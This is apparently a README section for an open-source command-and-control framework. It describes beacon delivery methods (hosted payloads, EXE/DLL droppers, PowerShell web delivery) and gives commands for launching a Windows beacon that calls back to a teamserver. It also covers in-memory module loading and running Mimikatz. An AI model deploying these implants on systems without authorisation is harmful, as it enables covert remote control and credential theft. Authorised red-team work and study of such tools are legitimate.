# Delivery

Beacons can be deliver using the integrated methods:  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/GenerateDropper.png?raw=true)  

| Mehode           | Description      |
| :--------------- | :--------------- |
| Host             | Upload a file on the teamserver to be downloaded by a web request from a web listener (http/https). |
| Generate         | Mode available: <br>WindowsExecutable generate 2 droppers, an EXE and a DLL from the appropriate beacon link to the given listener. |
| GenerateAndHost  | Mode available: <br>PowershellWebDelivery generate a payload that is store on the teamserver to be downloaded by a web request from a web listener (http/https), and the one-liner in powershell to deliver the payload. |


# Windows Beacon

Windows Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2Implant), but a compiled version is provided in ./Release/Beacons and ./Release/Modules to be able to use it directly.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/ReleaseModulesBeacons.png?raw=true)

To launch a beacon available in ./Release/Beacons use the following syntax on a windows machine:  

```
.\BeaconHttp.exe IP_TEAMSERVER PORT_LISTENER http/https
.\BeaconHttp.exe 10.10.52.5 8443 https
.\BeaconHttp.exe 10.10.52.5 80 http
```

When the Beacon is started and connect to the TeamServer, a new session is started from where you can interact with the Beacon:

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/NewSession.png?raw=true)

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/SessionInteract.png?raw=true)

Windows beacon uses primarily windows API and start with no module loaded. Modules are loaded at runtime using "MemoryModule" project to load DLL sent by the TeamServer to the beacon.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/loadModule.png?raw=true)

AssemblyExec & Inject, that use Donut project, make it possible to launch binary EXE, DLL, managed or unmanaged direclty from memory on the remote host.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/AssemblyExecMimikatz.png?raw=true)

Coff, that use COFFLoader project, is used to run Coff files.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/coffDir.png?raw=true)
